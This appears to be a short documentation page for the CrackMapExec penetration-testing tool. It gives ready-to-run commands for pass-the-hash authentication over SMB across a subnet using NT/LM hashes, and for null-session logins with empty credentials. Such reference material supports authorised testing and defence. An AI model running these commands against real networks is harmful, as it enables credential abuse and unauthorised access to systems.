# Passing-the-Hash
CME supports authenticating via SMB using Passing-The-Hash attacks with the ```-H``` flag:

```
crackmapexec smb 172.16.0.1/24 -u username -H LMHASH:NTHASH
```

```
crackmapexec smb 172.16.0.1/24 -u username -H NTHASH
```

# Null Sessions

You can log in with a null session by using '' as the username and/or password

Examples:

```
crackmapexec smb 172.16.0.1/24 -u '' -p ''
```